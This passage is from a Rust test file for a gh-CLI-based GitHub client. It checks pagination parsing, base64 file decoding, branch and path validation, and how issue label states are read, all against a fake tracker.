use serde_json::{Value, json};

use super::*;
use crate::factory::github::gh::command_text;
use crate::factory::github::{Answer, CodeHost, FakeTracker, IssueHost};

fn args(parts: &[&str]) -> Vec<String> {
    parts.iter().map(|part| part.to_string()).collect()
}

#[test]
fn pages_split_correctly_around_brackets_and_quotes_inside_strings() {
    let pages = "[{\"id\":1,\"body\":\"] [ } \\\" {\"}]\n[{\"id\":3,\"body\":\"s\"}]";
    #[derive(serde::Deserialize)]
    struct Row {
        id: u64,
    }
    let fake = FakeTracker::answering([Answer::ok(pages)]);
    let rows: Vec<Row> = gh_pages(&fake, &args(&["api", "x", "--paginate"]), "rows").unwrap();
    assert_eq!(rows.iter().map(|r| r.id).collect::<Vec<_>>(), vec![1, 3]);
}

#[test]
fn pages_printed_back_to_back_are_read_and_a_page_cut_short_is_a_parse_error() {
    #[derive(Debug, serde::Deserialize)]
    struct Row {
        id: u64,
    }
    let call = args(&["api", "x", "--paginate"]);
    let fake = FakeTracker::answering([Answer::ok("[{\"id\":1}][{\"id\":2}]")]);
    let rows: Vec<Row> = gh_pages(&fake, &call, "rows").unwrap();
    assert_eq!(rows.iter().map(|r| r.id).collect::<Vec<_>>(), vec![1, 2]);
    for cut in ["[{\"id\":1}][{\"id\":2}", "[{\"id\":1}] x", "{\"id\":1}"] {
        let fake = FakeTracker::answering([Answer::ok(cut)]);
        let error = gh_pages::<Row, _>(&fake, &call, "rows").unwrap_err();
        assert!(is_parse(&error), "{cut}: {error}");
    }
}

#[test]
fn empty_paginated_output_is_a_parse_error() {
    #[derive(Debug, serde::Deserialize)]
    struct Row {}
    let fake = FakeTracker::answering([Answer::ok(" \n")]);
    let error = gh_pages::<Row, _>(&fake, &args(&["api", "x"]), "JSON arrays of rows").unwrap_err();
    assert_eq!(
        error.to_string(),
        "`gh api x` returned unexpected output: JSON arrays of rows (output was empty)"
    );
}

#[test]
fn a_utc_second_is_exactly_yyyy_mm_dd_thh_mm_ssz() {
    for good in ["2026-10-04T10:13:16Z", "0000-00-00T00:00:00Z"] {
        assert!(is_utc_second(good), "{good}");
    }
    for bad in [
        "2026-10-04T10:13:16.000Z",
        "2026-10-04T10:13:16+00:00",
        "2026-10-04 10:13:16Z",
        "2026-10-04T10:13:16z",
        "2026-1-04T10:13:16Z",
        "",
        "2026-10-04T10:13:1٦Z",
    ] {
        assert!(!is_utc_second(bad), "{bad}");
    }
}

#[test]
fn a_graphql_call_for_a_repo_that_is_not_owner_name_is_a_parse_error() {
    assert_eq!(
        issue_query_args("softfac", "query", 6)
            .unwrap_err()
            .to_string(),
        "`gh api graphql` returned unexpected output: a repo written as owner/name, got `softfac`"
    );
    assert_eq!(
        issue_query_args("rawphp/softfac", "q", 6).unwrap(),
        args(&[
            "api",
            "graphql",
            "-f",
            "query=q",
            "-f",
            "owner=rawphp",
            "-f",
            "name=softfac",
            "-F",
            "number=6"
        ])
    );
}

const REPO: &str = "rawphp/softfac";
const BASE_SHA: &str = "9f8e7d6c5b4a39281706f5e4d3c2b1a098765432";
const FILE_SHA: &str = BASE_SHA;
const CONFIG_TEXT: &str = "factory:\n  instructors: [tomkaczocha]\n  base: main\n";
const CONFIG_B64: &str = "ZmFjdG9yeToKICBpbnN0cnVjdG9yczogW3RvbWthY3pvY2hhXQogIGJhc2U6IG1haW4K\n";
const HEAD_SHA: &str = "4f1c2d3e4a5b60718293a4b5c6d7e8f901234567";

fn is_parse(error: &TrackerError) -> bool {
    matches!(
        error,
        TrackerError::Other {
            kind: OtherKind::Parse,
            ..
        }
    )
}

fn is_refused(error: &TrackerError) -> bool {
    matches!(
        error,
        TrackerError::Other {
            kind: OtherKind::InvalidArgument,
            ..
        }
    )
}

fn is_failed(error: &TrackerError) -> bool {
    matches!(
        error,
        TrackerError::Other {
            kind: OtherKind::Failed,
            ..
        }
    )
}

fn ref_reply(sha: &str) -> String {
    format!(
        "{{\"ref\":\"refs/heads/main\",\"node_id\":\"REF_x\",\"url\":\"https://api.github.com/repos/rawphp/softfac/git/refs/heads/main\",\"object\":{{\"sha\":\"{sha}\",\"type\":\"commit\",\"url\":\"https://api.github.com/repos/rawphp/softfac/git/commits/{sha}\"}}}}"
    )
}

fn file_reply(kind: &str, encoding: &str, size: u64, content: &str) -> String {
    serde_json::json!({
        "name": "config.yml",
        "path": ".dw/config.yml",
        "sha": "abc",
        "size": size,
        "url": "https://api.github.com/repos/rawphp/softfac/contents/.dw/config.yml?ref=main",
        "type": kind,
        "content": content,
        "encoding": encoding,
        "_links": {"self": "x"},
    })
    .to_string()
}

fn encode_base64(bytes: &[u8]) -> String {
    const TABLE: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in bytes.chunks(3) {
        let n = chunk
            .iter()
            .enumerate()
            .fold(0u32, |n, (i, b)| n | (u32::from(*b) << (16 - 8 * i)));
        for i in 0..4 {
            if i <= chunk.len() {
                out.push(TABLE[((n >> (18 - 6 * i)) & 63) as usize] as char);
            } else {
                out.push('=');
            }
        }
    }
    out
}

#[test]
fn branch_tip_reads_the_full_commit_id_of_the_branch_with_the_exact_call() {
    let fake = FakeTracker::answering([Answer::ok(ref_reply(BASE_SHA))]);
    assert_eq!(branch_tip(&fake, REPO, "main").unwrap(), BASE_SHA);
    assert_eq!(
        fake.calls(),
        vec![args(&["api", "repos/rawphp/softfac/git/ref/heads/main"])]
    );
}

#[test]
fn branch_tip_keeps_slashes_in_the_branch_and_encodes_everything_else() {
    let fake = FakeTracker::answering([
        Answer::ok(ref_reply(BASE_SHA)),
        Answer::ok(ref_reply(BASE_SHA)),
    ]);
    branch_tip(&fake, REPO, "release/1.0").unwrap();
    branch_tip(&fake, REPO, "a b?c#d%e").unwrap();
    let calls = fake.calls();
    assert_eq!(
        calls[0][1],
        "repos/rawphp/softfac/git/ref/heads/release/1.0"
    );
    assert_eq!(
        calls[1][1],
        "repos/rawphp/softfac/git/ref/heads/a%20b%3Fc%23d%25e"
    );
}

#[test]
fn branch_tip_refuses_an_answer_that_is_not_a_commit_id_or_not_a_commit() {
    let tag = ref_reply(&BASE_SHA.to_uppercase()).replace("commit", "tag");
    for answer in [
        ref_reply("main"),
        ref_reply("9f8e7d6c5b4a3928"),
        tag,
        "{\"object\":{\"type\":\"commit\"}}".to_string(),
        "[]".to_string(),
        "not json".to_string(),
    ] {
        let fake = FakeTracker::answering([Answer::ok(answer.clone())]);
        let error = branch_tip(&fake, REPO, "main").unwrap_err();
        assert!(is_parse(&error), "{answer}: {error}");
    }
}

#[test]
fn branch_tip_accepts_a_64_digit_id() {
    let sha = "a".repeat(64);
    let fake = FakeTracker::answering([Answer::ok(ref_reply(&sha))]);
    assert_eq!(branch_tip(&fake, REPO, "main").unwrap(), sha);
}

#[test]
fn branch_tip_refuses_a_branch_name_that_could_leave_the_refs_path_with_no_call() {
    for branch in ["", "..", "../x", "a/../b", "./x", "/x", "x//y", "x/"] {
        let fake = FakeTracker::answering([Answer::ok(ref_reply(BASE_SHA))]);
        let error = branch_tip(&fake, REPO, branch).unwrap_err();
        assert!(is_refused(&error), "{branch}: {error}");
        assert!(fake.calls().is_empty(), "{branch}");
    }
}

#[test]
fn branch_tip_of_a_branch_that_is_not_there_is_the_gh_failure() {
    let fake = FakeTracker::answering([Answer::fail(1, "gh: Not Found (HTTP 404)")]);
    let error = branch_tip(&fake, REPO, "gone").unwrap_err();
    assert!(matches!(error, TrackerError::NotFound { .. }), "{error}");
}

#[test]
fn default_branch_reads_the_repo_from_the_api_with_the_exact_call() {
    let fake = FakeTracker::answering([Answer::ok(
        "{\"id\":1,\"name\":\"softfac\",\"full_name\":\"rawphp/softfac\",\"default_branch\":\"main\",\"private\":true}",
    )]);
    assert_eq!(default_branch(&fake, REPO).unwrap(), "main");
    assert_eq!(fake.calls(), vec![args(&["api", "repos/rawphp/softfac"])]);
}

#[test]
fn default_branch_refuses_an_answer_without_one() {
    for answer in [
        "{\"name\":\"softfac\"}",
        "{\"default_branch\":\"\"}",
        "{\"default_branch\":null}",
        "[]",
        "no",
    ] {
        let fake = FakeTracker::answering([Answer::ok(answer)]);
        let error = default_branch(&fake, REPO).unwrap_err();
        assert!(is_parse(&error), "{answer}: {error}");
    }
}

#[test]
fn file_at_reads_a_file_at_a_commit_with_the_exact_call_and_decodes_it() {
    let fake = FakeTracker::answering([Answer::ok(file_reply("file", "base64", 51, CONFIG_B64))]);
    assert_eq!(
        file_at(&fake, REPO, ".dw/config.yml", FILE_SHA).unwrap(),
        CONFIG_TEXT
    );
    assert_eq!(
        fake.calls(),
        vec![args(&[
            "api",
            &format!("repos/rawphp/softfac/contents/.dw/config.yml?ref={FILE_SHA}")
        ])]
    );
}

#[test]
fn file_at_decodes_content_wrapped_over_several_lines_and_padded() {
    let b64 = "YWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFh\nYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYQo=\n";
    let fake = FakeTracker::answering([Answer::ok(file_reply("file", "base64", 101, b64))]);
    assert_eq!(
        file_at(&fake, REPO, ".dw/config.yml", FILE_SHA).unwrap(),
        format!("{}\n", "a".repeat(100))
    );
}

#[test]
fn file_at_refuses_a_file_over_the_size_cap_even_when_its_content_is_whole() {
    let size = MAX_FILE_BYTES + 1;
    let content = encode_base64("a".repeat(size as usize).as_bytes());
    let fake = FakeTracker::answering([Answer::ok(file_reply("file", "base64", size, &content))]);
    let error = file_at(&fake, REPO, ".dw/config.yml", FILE_SHA).unwrap_err();
    assert!(is_parse(&error), "{error}");
    assert!(error.to_string().contains("it is too big"), "{error}");
}

#[test]
fn file_at_refuses_what_is_not_a_plain_complete_file() {
    for answer in [
        "[{\"type\":\"file\",\"name\":\"config.yml\"}]".to_string(),
        file_reply("symlink", "base64", 51, CONFIG_B64),
        file_reply("submodule", "base64", 51, CONFIG_B64),
        file_reply("file", "none", 2_000_000, ""),
        file_reply("file", "none", 51, CONFIG_B64),
        file_reply("file", "utf-8", 51, CONFIG_B64),
        file_reply("file", "base64", 5_000, CONFIG_B64),
        file_reply("file", "base64", 10, CONFIG_B64),
        file_reply("file", "base64", MAX_FILE_BYTES + 1, CONFIG_B64),
        file_reply("file", "base64", 51, "!!!not base64!!!"),
        file_reply("file", "base64", 3, "//4K\n"),
        "not json".to_string(),
    ] {
        let fake = FakeTracker::answering([Answer::ok(answer.clone())]);
        let error = file_at(&fake, REPO, ".dw/config.yml", FILE_SHA).unwrap_err();
        assert!(is_parse(&error), "{answer}: {error}");
    }
}

#[test]
fn file_at_refuses_base64_whose_padding_does_not_fit_its_length() {
    for (b64, size) in [("YQ=", 1), ("YWI==", 2), ("YQ", 1), ("YQ==YQ==", 2)] {
        let fake = FakeTracker::answering([Answer::ok(file_reply("file", "base64", size, b64))]);
        let error = file_at(&fake, REPO, ".dw/config.yml", FILE_SHA).unwrap_err();
        assert!(is_parse(&error), "{b64}: {error}");
    }
    for (b64, want) in [("YQ==", "a"), ("YWI=", "ab")] {
        let fake = FakeTracker::answering([Answer::ok(file_reply(
            "file",
            "base64",
            want.len() as u64,
            b64,
        ))]);
        assert_eq!(
            file_at(&fake, REPO, ".dw/config.yml", FILE_SHA).unwrap(),
            want
        );
    }
}

#[test]
fn file_at_refuses_base64_whose_padding_bits_are_not_zero() {
    let fake = FakeTracker::answering([Answer::ok(file_reply("file", "base64", 1, "YR=="))]);
    let error = file_at(&fake, REPO, ".dw/config.yml", FILE_SHA).unwrap_err();
    assert!(is_parse(&error), "{error}");
}

#[test]
fn file_at_makes_no_call_for_a_ref_that_is_not_a_full_commit_id_or_a_path_that_could_leave() {
    for (path, sha) in [
        (".dw/config.yml", "main"),
        (".dw/config.yml", "9f8e7d6c"),
        (".dw/config.yml", "9f8e7d6c5b4a39281706f5e4d3c2b1a09876543g"),
        ("../x", FILE_SHA),
        ("a//b", FILE_SHA),
        ("", FILE_SHA),
        ("a b", FILE_SHA),
        ("a?ref=main", FILE_SHA),
    ] {
        let fake =
            FakeTracker::answering([Answer::ok(file_reply("file", "base64", 51, CONFIG_B64))]);
        let error = file_at(&fake, REPO, path, sha).unwrap_err();
        assert!(is_refused(&error), "{path} {sha}: {error}");
        assert!(fake.calls().is_empty(), "{path} {sha}");
    }
}

#[test]
fn file_at_of_a_file_that_is_not_there_is_the_gh_failure() {
    let fake = FakeTracker::answering([Answer::fail(1, "gh: Not Found (HTTP 404)")]);
    let error = file_at(&fake, REPO, ".dw/config.yml", FILE_SHA).unwrap_err();
    assert!(matches!(error, TrackerError::NotFound { .. }), "{error}");
}

const LIST_ONE: &str = "[{\"assignees\":[{\"id\":\"MDQ6VXNlcjE=\",\"login\":\"rawphp\",\"name\":\"Tom\"}],\"labels\":[{\"id\":\"LA_1\",\"name\":\"factory:needs-info\",\"description\":\"d\",\"color\":\"d93f0b\"}],\"number\":6,\"title\":\"GitHub client\"}]";
const LIST_MANY: &str = "[{\"assignees\":[],\"labels\":[],\"number\":6,\"title\":\"GitHub client\"},{\"assignees\":[{\"login\":\"a\"},{\"login\":\"b\"}],\"labels\":[{\"name\":\"factory:ready\"},{\"name\":\"Postponed\"}],\"number\":9,\"title\":\"Daemon loop\"}]";
const ISSUE_VIEW: &str = "{\"assignees\":[{\"login\":\"rawphp\"}],\"author\":{\"id\":\"MDQ6VXNlcjE=\",\"is_bot\":false,\"login\":\"tomkaczocha\",\"name\":\"Tom\"},\"body\":\"Build the runner.\\n\\n- one\\n- two\",\"labels\":[{\"name\":\"factory:ready\"},{\"name\":\"phase:1\"}],\"number\":10,\"state\":\"OPEN\",\"title\":\"Build step\"}";

fn listing_of(count: u64) -> String {
    let rows: Vec<String> = (1..=count)
        .rev()
        .map(|n| {
            format!("{{\"assignees\":[],\"labels\":[],\"number\":{n},\"title\":\"issue {n}\"}}")
        })
        .collect();
    format!("[{}]", rows.join(","))
}

fn issue_json(labels: &[&str], assignees: &[&str], body: &str) -> String {
    let assignees: Vec<String> = assignees
        .iter()
        .map(|n| format!("{{\"login\":\"{n}\"}}"))
        .collect();
    let labels: Vec<String> = labels
        .iter()
        .map(|n| format!("{{\"name\":\"{n}\"}}"))
        .collect();
    format!(
        "{{\"assignees\":[{}],\"author\":null,\"body\":{body},\"labels\":[{}],\"number\":10,\"state\":\"OPEN\",\"title\":\"Build step\"}}",
        assignees.join(","),
        labels.join(",")
    )
}

fn issue_view_call(number: &str) -> Vec<String> {
    args(&[
        "issue",
        "view",
        number,
        "--repo",
        REPO,
        "--json",
        "number,title,body,labels,assignees,state,author",
    ])
}

#[test]
fn list_issues_with_none() {
    let fake = FakeTracker::answering([Answer::ok("[]")]);
    let issues = list_issues(&fake, REPO, State::Ready).unwrap();
    assert_eq!(
        issues,
        Listing {
            items: vec![],
            cut: false
        }
    );
    assert_eq!(
        fake.calls(),
        vec![args(&[
            "issue",
            "list",
            "--repo",
            REPO,
            "--state",
            "open",
            "--label",
            "factory:ready",
            "--limit",
            "201",
            "--json",
            "number,title,assignees,labels",
        ])]
    );
}

#[test]
fn a_spawn_failure_is_a_spawn_error_carrying_the_args() {
    let fake = FakeTracker::answering([Answer::NotStarted("gh not found".into())]);
    let error = list_issues(&fake, REPO, State::Ready).unwrap_err();
    assert_eq!(
        fake.calls()[0][..4],
        args(&["issue", "list", "--repo", REPO])[..]
    );
    let message = error.to_string();
    assert!(
        message.contains("gh issue list --repo rawphp/softfac"),
        "{message}"
    );
    assert!(message.contains("gh not found"), "{message}");
}

#[test]
fn list_issues_with_one_ignores_unknown_fields() {
    let fake = FakeTracker::answering([Answer::ok(LIST_ONE)]);
    let issues = list_issues(&fake, REPO, State::NeedsInfo).unwrap();
    assert_eq!(
        issues.items,
        vec![IssueSummary {
            number: 6.into(),
            title: "GitHub client".into(),
            assignees: vec!["rawphp".into()],
            labels: vec!["factory:needs-info".into()],
        }]
    );
    assert_eq!(fake.calls()[0][7], "factory:needs-info");
}

#[test]
fn list_issues_with_several_carries_each_ones_label_names_or_none() {
    let fake = FakeTracker::answering([Answer::ok(LIST_MANY)]);
    let issues = list_issues(&fake, REPO, State::Ready).unwrap();
    assert_eq!(
        issues.items,
        vec![
            IssueSummary {
                number: 6.into(),
                title: "GitHub client".into(),
                assignees: vec![],
                labels: vec![],
            },
            IssueSummary {
                number: 9.into(),
                title: "Daemon loop".into(),
                assignees: vec!["a".into(), "b".into()],
                labels: vec!["factory:ready".into(), "Postponed".into()],
            },
        ]
    );
}

#[test]
fn list_issues_past_the_limit_returns_the_first_200_and_says_it_was_cut() {
    assert_eq!(LIST_LIMIT, 200);
    let fake = FakeTracker::answering([Answer::ok(listing_of(201))]);
    let issues = list_issues(&fake, REPO, State::Ready).unwrap();
    assert!(issues.cut);
    assert_eq!(issues.items.len(), 200);
    assert_eq!(
        issues.items.iter().map(|i| i.number).collect::<Vec<_>>(),
        (2..=201).rev().collect::<Vec<u64>>()
    );
    assert_eq!(fake.calls()[0][9], "201");
}

#[test]
fn list_issues_at_the_limit_returns_them_all_and_says_nothing() {
    let fake = FakeTracker::answering([Answer::ok(listing_of(200))]);
    let issues = list_issues(&fake, REPO, State::Ready).unwrap();
    assert!(!issues.cut);
    assert_eq!(issues.items.len(), 200);
}

#[test]
fn malformed_json_is_a_parse_error_carrying_the_args() {
    let fake = FakeTracker::answering([Answer::ok("not json")]);
    let error = list_issues(&fake, REPO, State::Ready).unwrap_err();
    let message = error.to_string();
    assert!(is_parse(&error), "{message}");
    assert!(message.contains("JSON array of issues"), "{message}");
    assert!(message.contains("unexpected output"), "{message}");
    assert!(
        message.contains("gh issue list --repo rawphp/softfac"),
        "{message}"
    );
}

#[test]
fn issue_reads_the_real_shape_with_the_exact_call() {
    let fake = FakeTracker::answering([Answer::ok(ISSUE_VIEW)]);
    let detail = issue(&fake, REPO, 10).unwrap();
    assert_eq!(fake.calls(), vec![issue_view_call("10")]);
    assert_eq!(
        detail,
        IssueDetail {
            number: 10.into(),
            title: "Build step".into(),
            body: "Build the runner.\n\n- one\n- two".into(),
            labels: vec!["factory:ready".into(), "phase:1".into()],
            assignees: vec!["rawphp".into()],
            author: Some("tomkaczocha".into()),
            state: Some(State::Ready),
            closed: false,
        }
    );
}

#[test]
fn issue_says_when_github_has_it_closed_and_keeps_its_factory_label() {
    let fake = FakeTracker::answering([Answer::ok(
        ISSUE_VIEW.replace("\"state\":\"OPEN\"", "\"state\":\"CLOSED\""),
    )]);
    let detail = issue(&fake, REPO, 10).unwrap();
    assert!(detail.closed);
    assert_eq!(detail.state, Some(State::Ready));
}

#[test]
fn factory_state_is_the_one_factory_label_and_none_for_none_several_or_an_unknown_one() {
    let labels = |names: &[&str]| -> Vec<String> { names.iter().map(|n| n.to_string()).collect() };
    assert_eq!(
        factory_state(&labels(&["bug", "factory:building", "p1"])),
        Some(State::Building)
    );
    assert_eq!(factory_state(&labels(&[])), None);
    assert_eq!(factory_state(&labels(&["bug"])), None);
    assert_eq!(
        factory_state(&labels(&["factory:ready", "factory:building"])),
        None
    );
    assert_eq!(factory_state(&labels(&["factory:unheard-of"])), None);
}

#[test]
fn issue_author_is_null_when_gh_gives_null_or_nothing() {
    let without_author = {
        let start = ISSUE_VIEW.find("\"author\":{").unwrap();
        let end = start + ISSUE_VIEW[start..].find("},").unwrap() + 2;
        format!("{}{}", &ISSUE_VIEW[..start], &ISSUE_VIEW[end..])
    };
    let fake = FakeTracker::answering([
        Answer::ok(issue_json(&[], &[], "\"b\"")),
        Answer::ok(without_author),
    ]);
    assert_eq!(issue(&fake, REPO, 10).unwrap().author, None);
    assert_eq!(issue(&fake, REPO, 10).unwrap().author, None);
}

#[test]
fn issue_state_is_null_with_no_factory_label() {
    let fake = FakeTracker::answering([Answer::ok(issue_json(&["phase:1", "bug"], &[], "\"b\""))]);
    let detail = issue(&fake, REPO, 10).unwrap();
    assert_eq!(detail.state, None);
    assert!(detail.assignees.is_empty());
}

#[test]
fn issue_state_is_the_one_factory_label() {
    let fake = FakeTracker::answering([Answer::ok(issue_json(
        &["bug", "factory:needs-info"],
        &[],
        "\"b\"",
    ))]);
    assert_eq!(
        issue(&fake, REPO, 10).unwrap().state,
        Some(State::NeedsInfo)
    );
}

#[test]
fn issue_state_is_null_with_two_factory_labels() {
    let fake = FakeTracker::answering([Answer::ok(issue_json(
        &["factory:ready", "factory:building"],
        &[],
        "\"b\"",
    ))]);
    assert_eq!(issue(&fake, REPO, 10).unwrap().state, None);
}

#[test]
fn issue_state_is_null_for_an_unknown_factory_label() {
    let fake = FakeTracker::answering([Answer::ok(issue_json(&["factory:bogus"], &[], "\"b\""))]);
    assert_eq!(issue(&fake, REPO, 10).unwrap().state, None);
}

#[test]
fn issue_state_is_null_with_a_bogus_and_a_real_factory_label_in_either_order() {
    for labels in [
        ["factory:bogus", "factory:ready"],
        ["factory:ready", "factory:bogus"],
    ] {
        let fake = FakeTracker::answering([Answer::ok(issue_json(&labels, &[], "\"b\""))]);
        assert_eq!(issue(&fake, REPO, 10).unwrap().state, None, "{labels:?}");
    }
}

#[test]
fn issue_with_a_null_body_has_an_empty_body_and_keeps_every_assignee() {
    let fake = FakeTracker::answering([Answer::ok(issue_json(
        &["factory:ready"],
        &["a", "b"],
        "null",
    ))]);
    let detail = issue(&fake, REPO, 10).unwrap();
    assert_eq!(detail.body, "");
    assert_eq!(detail.assignees, vec!["a".to_string(), "b".to_string()]);
}

#[test]
fn issue_errors_are_typed() {
    let failing = FakeTracker::answering([Answer::fail(1, "not found")]);
    let failed = issue(&failing, REPO, 10).unwrap_err();
    assert!(is_failed(&failed), "{failed}");
    assert!(failed.to_string().contains("status 1"), "{failed}");

    let wrong = FakeTracker::answering([Answer::ok("[]")]);
    assert!(is_parse(&issue(&wrong, REPO, 10).unwrap_err()));

    let null_assignees = FakeTracker::answering([Answer::ok("{\"assignees\":null}")]);
    assert!(is_parse(&issue(&null_assignees, REPO, 10).unwrap_err()));
}

#[test]
fn issue_uses_the_number_it_is_given() {
    let fake = FakeTracker::answering([Answer::ok(issue_json(&["factory:ready"], &[], "\"b\""))]);
    issue(&fake, REPO, 7).unwrap();
    assert_eq!(fake.calls()[0][..3], args(&["issue", "view", "7"])[..]);
}

fn repo_name_call() -> Vec<String> {
    let (owner, name) = REPO.split_once('/').unwrap();
    args(&[
        "api",
        "graphql",
        "-f",
        "query=query($owner: String!, $name: String!) { repository(owner: $owner, name: $name) { nameWithOwner } }",
        "-f",
        &format!("owner={owner}"),
        "-f",
        &format!("name={name}"),
    ])
}

fn repo_named() -> Answer {
    Answer::ok(json!({"data": {"repository": {"nameWithOwner": REPO}}}).to_string())
}

fn issue_labels_call(numbers: &[u64]) -> Vec<String> {
    let declared: Vec<String> = numbers.iter().map(|n| format!("$u{n}: URI!")).collect();
    let asked: Vec<String> = numbers
        .iter()
        .map(|n| format!("i{n}: resource(url: $u{n}) {{ ...Labelled }}"))
        .collect();
    let mut call = args(&[
        "api",
        "graphql",
        "-f",
        &format!(
            "query=query({}) {{ {} }} fragment Labelled on Issue {{ number state labels(first: 100) {{ nodes {{ name }} }} }}",
            declared.join(", "),
            asked.join(" ")
        ),
    ]);
    for n in numbers {
        call.push("-f".into());
        call.push(format!("u{n}=https://github.com/{REPO}/issues/{n}"));
    }
    call
}

fn all_stuck(numbers: &[u64]) -> String {
    let data: serde_json::Map<String, Value> = numbers
        .iter()
        .map(|n| (format!("i{n}"), labelled(*n, "OPEN", &["factory:stuck"])))
        .collect();
    json!({ "data": data }).to_string()
}

fn labelled(number: u64, state: &str, labels: &[&str]) -> Value {
    json!({
        "number": number,
        "state": state,
        "labels": {"nodes": labels.iter().map(|name| json!({"name": name})).collect::<Vec<_>>()},
    })
}

#[test]
fn issue_labels_reads_the_labels_and_state_of_each_number_in_one_call() {
    let fake = FakeTracker::new();
    fake.on(repo_name_call(), repo_named());
    fake.on(
        issue_labels_call(&[5, 7]),
        Answer::ok(
            json!({"data": {
                "i5": labelled(5, "OPEN", &["factory:stuck", "type:fix"]),
                "i7": labelled(7, "CLOSED", &["factory:stuck"]),
            }})
            .to_string(),
        ),
    );
    let read = issue_labels(&fake, REPO, &[7, 5, 7]).unwrap();
    assert_eq!(fake.calls().len(), 2, "{:?}", fake.calls());
    assert_eq!(
        read.into_iter().collect::<Vec<_>>(),
        vec![
            (
                5.into(),
                IssueLabels {
                    number: 5.into(),
                    labels: vec!["factory:stuck".into(), "type:fix".into()],
                    closed: false,
                }
            ),
            (
                7.into(),
                IssueLabels {
                    number: 7.into(),
                    labels: vec!["factory:stuck".into()],
                    closed: true,
                }
            ),
        ]
    );
}

#[test]
fn issue_labels_leaves_out_a_number_github_does_not_return() {
    let fake = FakeTracker::new();
    fake.on(repo_name_call(), repo_named());
    fake.on(
        issue_labels_call(&[5, 8, 9]),
        Answer::ok(
            json!({"data": {
                "i5": labelled(5, "OPEN", &[]),
                "i8": {},
                "i9": null,
            }})
            .to_string(),
        ),
    );
    let read = issue_labels(&fake, REPO, &[5, 8, 9]).unwrap();
    assert_eq!(read.keys().copied().collect::<Vec<_>>(), vec![5]);
    assert_eq!(read[&5.into()].labels, Vec::<String>::new());
}

#[test]
fn issue_labels_leaves_out_an_issue_github_answers_with_another_number() {
    let fake = FakeTracker::new();
    fake.on(repo_name_call(), repo_named());
    fake.on(
        issue_labels_call(&[5, 6]),
        Answer::ok(
            json!({"data": {
                "i5": labelled(12, "OPEN", &["factory:stuck"]),
                "i6": labelled(6, "OPEN", &["factory:stuck"]),
            }})
            .to_string(),
        ),
    );
    let read = issue_labels(&fake, REPO, &[5, 6]).unwrap();
    assert_eq!(read.keys().copied().collect::<Vec<_>>(), vec![6]);
}

#[test]
fn issue_labels_of_no_number_makes_no_call() {
    let fake = FakeTracker::new();
    assert!(issue_labels(&fake, REPO, &[]).unwrap().is_empty());
    assert!(fake.calls().is_empty());
}

#[test]
fn issue_labels_reads_more_than_100_numbers_100_to_a_call() {
    let fake = FakeTracker::new();
    fake.on(repo_name_call(), repo_named());
    let first: Vec<u64> = (1..=100).collect();
    fake.on(issue_labels_call(&first), Answer::ok(all_stuck(&first)));
    fake.on(
        issue_labels_call(&[101]),
        Answer::ok(json!({"data": {"i101": labelled(101, "CLOSED", &[])}}).to_string()),
    );
    let asked: Vec<u64> = (1..=101).rev().collect();
    let read = issue_labels(&fake, REPO, &asked).unwrap();
    assert_eq!(fake.calls().len(), 3, "{:?}", fake.calls());
    assert_eq!(
        read.keys().copied().collect::<Vec<_>>(),
        (1..=101).collect::<Vec<u64>>()
    );
    assert!(read[&101.into()].closed);
    assert!(!read[&100.into()].closed);
}

#[test]
fn issue_labels_fails_when_any_of_its_calls_fails() {
    let first: Vec<u64> = (1..=100).collect();
    let fake = FakeTracker::answering([
        repo_named(),
        Answer::ok(all_stuck(&first)),
        Answer::fail(1, "boom"),
    ]);
    let asked: Vec<u64> = (1..=101).collect();
    let error = issue_labels(&fake, REPO, &asked).unwrap_err();
    assert!(is_failed(&error), "{error}");
    assert_eq!(fake.calls().len(), 3, "{:?}", fake.calls());
}

#[test]
fn issue_labels_errors_are_typed() {
    let failing = FakeTracker::answering([repo_named(), Answer::fail(1, "boom")]);
    let failed = issue_labels(&failing, REPO, &[5]).unwrap_err();
    assert!(is_failed(&failed), "{failed}");
    assert!(failed.to_string().contains("status 1"), "{failed}");

    for wrong in [
        "[]".to_string(),
        json!({"data": null}).to_string(),
        json!({"data": {}}).to_string(),
        json!({"data": {"i5": {"number": 5, "state": "OPEN"}}}).to_string(),
        json!({"data": {"i5": labelled(5, "GONE", &[])}}).to_string(),
    ] {
        let fake = FakeTracker::answering([repo_named(), Answer::ok(wrong.clone())]);
        let error = issue_labels(&fake, REPO, &[5]).unwrap_err();
        assert!(is_parse(&error), "{wrong}: {error}");
    }
}

#[test]
fn issue_labels_refuses_a_repo_not_written_as_owner_name_before_any_call() {
    for repo in [
        "rawphp",
        "rawphp/soft\"fac",
        "rawphp/softfac/x",
        "../softfac",
        "/softfac",
    ] {
        let fake = FakeTracker::new();
        let error = issue_labels(&fake, repo, &[5]).unwrap_err();
        assert!(is_refused(&error), "{repo}: {error}");
        assert!(fake.calls().is_empty(), "{repo}");
    }
}

mod the_repos_own_name {
    use super::*;
    use crate::factory::github::read::case_sensitive::CaseSensitive;

    const SPELLED: &str = "Trilogy-Care/tc-supplier-portal-v2";
    const LOWER: &str = "trilogy-care/tc-supplier-portal-v2";

    fn github() -> CaseSensitive {
        CaseSensitive::new(SPELLED)
            .with(2796, "OPEN", &["factory:stuck", "type:fix"])
            .with(2797, "CLOSED", &[])
    }

    fn names_read(calls: &[Vec<String>]) -> usize {
        calls
            .iter()
            .filter(|call| call.iter().any(|arg| arg.contains("nameWithOwner")))
            .count()
    }

    #[test]
    fn an_issue_is_found_whatever_the_case_of_the_repo_given() {
        for repo in [LOWER, SPELLED, "TRILOGY-CARE/TC-Supplier-Portal-V2"] {
            let read = issue_labels(&github(), repo, &[2796, 2797]).unwrap();
            assert_eq!(
                read.into_values().collect::<Vec<_>>(),
                vec![
                    IssueLabels {
                        number: 2796.into(),
                        labels: vec!["factory:stuck".into(), "type:fix".into()],
                        closed: false,
                    },
                    IssueLabels {
                        number: 2797.into(),
                        labels: Vec::new(),
                        closed: true,
                    },
                ],
                "{repo}"
            );
        }
    }

    #[test]
    fn a_number_github_has_no_issue_for_is_left_out() {
        let read = issue_labels(&github(), LOWER, &[2796, 9999]).unwrap();
        assert_eq!(read.into_keys().collect::<Vec<_>>(), vec![2796]);
    }

    #[test]
    fn it_is_read_once_however_many_hundreds_of_numbers() {
        let github = github();
